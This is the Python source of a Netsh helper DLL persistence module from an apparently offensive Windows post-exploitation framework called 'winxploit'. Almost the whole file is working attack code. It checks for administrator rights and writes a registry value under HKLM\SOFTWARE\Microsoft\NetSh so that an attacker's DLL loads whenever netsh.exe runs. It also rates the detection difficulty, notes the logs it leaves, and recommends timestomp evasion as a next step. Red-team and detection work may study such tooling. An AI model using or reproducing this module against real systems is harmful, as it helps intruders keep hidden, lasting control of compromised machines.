"""
winxploit.modules.persistence.netsh_helper - Netsh Helper DLL Persistence
==========================================================================

Establishes persistence by registering a DLL as a Netsh helper extension.
Whenever ``netsh.exe`` is launched (including by system processes, scripts,
or group policy), Windows loads all registered helper DLLs.

**Mechanism**: Netsh helper DLLs are registered in the registry at:
``HKLM\\SOFTWARE\\Microsoft\\NetSh``

Each named value under this key points to a DLL that ``netsh.exe`` loads
via ``LoadLibrary()`` at startup.  The DLL's ``DllMain`` and the exported
``InitHelperDll`` function are called, giving the attacker code execution
in the context of ``netsh.exe``.

OPSEC considerations:
    - **LOW** (detection difficulty): Netsh helpers are an obscure persistence
      mechanism that is rarely monitored.  The DLL loads inside the
      legitimate ``netsh.exe`` process.
    - Registry write events (Sysmon Event ID 13) capture the modification.
    - Module load events (Sysmon Event ID 7) show the DLL loading.
    - Requires Administrator access (HKLM write).

Prerequisites:
    - Local Administrator access.
    - The malicious DLL must export ``InitHelperDll`` (or at minimum have
      a ``DllMain`` entry point).

MITRE ATT&CK: T1546.007 (Event Triggered Execution: Netsh Helper DLL)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_NETSH_REG_KEY = r"HKLM\SOFTWARE\Microsoft\NetSh"


class NetshHelperPersistence(BaseModule):
    """Establish persistence by registering a Netsh helper DLL.

    Adds a registry value under ``HKLM\\SOFTWARE\\Microsoft\\NetSh`` that
    points to the attacker's DLL.  The DLL is loaded whenever ``netsh.exe``
    runs, including during system maintenance tasks and group policy
    processing.

    Workflow:
        1. Verify Administrator privileges.
        2. Check the Netsh registry key for existing helpers.
        3. Register the malicious DLL as a new helper.
        4. Verify the registration.
        5. Optionally trigger the helper by invoking netsh briefly.
        6. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/netsh_helper"
    description = (
        "Register a Netsh helper DLL for persistence -- loaded whenever "
        "netsh.exe runs (system maintenance, GPO, or manual invocation)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1546/007/",
        "https://docs.microsoft.com/en-us/windows-server/networking/technologies/netsh/netsh-contexts",
        "https://github.com/outflanknl/NetshHelperBeacon",
    ]
    mitre_attack = ["T1546.007"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Registry value under HKLM\\SOFTWARE\\Microsoft\\NetSh (Sysmon Event ID 13)",
        "DLL loaded by netsh.exe (Sysmon Event ID 7)",
        "netsh.exe process creation (Sysmon Event ID 1)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _helper_registered: bool
    _helper_name: str

    def __init__(self) -> None:
        self._helper_registered = False
        self._helper_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="DLL_PATH",
            description="Full path to the Netsh helper DLL on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="HELPER_NAME",
            description="Registry value name for the helper",
            option_type=OptionType.STRING,
            required=True,
            default="netsecurity",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for Netsh helper persistence.

        Validates:
            1. Target is Windows.
            2. netsh.exe is available.
            3. Administrator privileges.
            4. Helper name is not already registered.
        """
        helper_name = self.get_option("HELPER_NAME")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            stdout, _, rc = await self._exec(session, "where netsh.exe")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="netsh.exe not found on target"
                )

            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Netsh helper registration requires Administrator privileges"
                )

            # Check for existing helper with same name
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_NETSH_REG_KEY}" /v "{helper_name}" 2>nul',
            )
            if rc == 0 and helper_name.lower() in stdout.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Netsh helper '{helper_name}' already exists -- "
                        "will overwrite"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Netsh helper persistence available -- Administrator "
                    f"access confirmed, helper name '{helper_name}' is free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Register the Netsh helper DLL for persistence.

        Steps:
            1. Verify Administrator privileges.
            2. Verify the DLL exists on target.
            3. Add the registry value under the NetSh key.
            4. Verify the registration.
            5. Optionally invoke netsh to trigger immediate load.
            6. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Netsh Helper DLL")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        dll_path = self.get_option("DLL_PATH")
        helper_name = self.get_option("HELPER_NAME")

        # Sanitize user-provided inputs to prevent command injection
        try:
            dll_path = sanitize_command_arg(dll_path)
            helper_name = sanitize_command_arg(helper_name)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}"
            )

        self._helper_name = helper_name

        output_lines.append(f"[*] DLL path      : {dll_path}")
        output_lines.append(f"[*] Helper name   : {helper_name}")
        output_lines.append(f"[*] Registry key  : {_NETSH_REG_KEY}")
        output_lines.append("")

        try:
            # Admin check
            output_lines.append("[*] Verifying Administrator privileges ...")
            is_admin = await self._is_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error="Netsh helper registration requires Administrator privileges",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

            # Verify DLL
            output_lines.append("[*] Checking helper DLL ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dll_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout.upper():
                return ModuleResult.failure(
                    error=f"Helper DLL not found at {dll_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] DLL confirmed: {dll_path}")
            output_lines.append("")

            # List existing helpers for context
            output_lines.append("[*] Enumerating existing Netsh helpers ...")
            stdout, _, rc = await self._exec(
                session, f'reg query "{_NETSH_REG_KEY}" 2>nul'
            )
            if rc == 0 and stdout.strip():
                helpers = [
                    line.strip() for line in stdout.splitlines()
                    if "REG_SZ" in line
                ]
                output_lines.append(f"[*] Found {len(helpers)} existing helpers")
                for h in helpers[:10]:
                    output_lines.append(f"    {h.strip()}")
            output_lines.append("")

            # Register the helper
            output_lines.append("[*] Registering Netsh helper DLL ...")
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_NETSH_REG_KEY}" /v "{helper_name}" '
                f'/t REG_SZ /d "{dll_path}" /f',
            )
            if rc != 0:
                error_detail = stderr.strip()
                return ModuleResult.failure(
                    error=f"Failed to register helper: {error_detail}",
                    output="\n".join(output_lines),
                )

            self._helper_registered = True
            output_lines.append(f"[+] Helper '{helper_name}' registered")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{_NETSH_REG_KEY}\\{helper_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f'reg delete "{_NETSH_REG_KEY}" /v "{helper_name}" /f'
                    ),
                    description=(
                        f"Netsh helper DLL: {helper_name} -> {dll_path}"
                    ),
                )
            )
            output_lines.append("")

            # Verify
            output_lines.append("[*] Verifying registration ...")
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_NETSH_REG_KEY}" /v "{helper_name}" 2>nul',
            )
            if rc == 0 and dll_path.lower() in stdout.lower():
                output_lines.append("[+] Registration verified")
            else:
                output_lines.append(
                    "[!] Could not verify registration (may still be active)"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Helper    : {helper_name}")
            output_lines.append(f"    DLL       : {dll_path}")
            output_lines.append("    Trigger   : any netsh.exe invocation")
            output_lines.append("    Context   : netsh.exe process context")
            output_lines.append(
                "    Note: The DLL loads whenever netsh.exe is "
                "called by the system, GPO, or manually"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Netsh helper persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "netsh_helper_dll",
                "helper_name": helper_name,
                "dll_path": dll_path,
                "registry_key": _NETSH_REG_KEY,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1546.007"],
            next_recommended=[
                "persistence/com_hijack",
                "persistence/print_monitor",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the Netsh helper registration to undo persistence.

        Returns ``True`` if the registry value was successfully deleted.
        """
        if not self._helper_registered or not self._helper_name:
            return True

        try:
            _, _, rc = await self._exec(
                session,
                f'reg delete "{_NETSH_REG_KEY}" /v "{self._helper_name}" /f',
            )
            if rc == 0:
                self._helper_registered = False
                return True

            # Verify deletion
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_NETSH_REG_KEY}" /v "{self._helper_name}" 2>nul',
            )
            if rc != 0:
                self._helper_registered = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
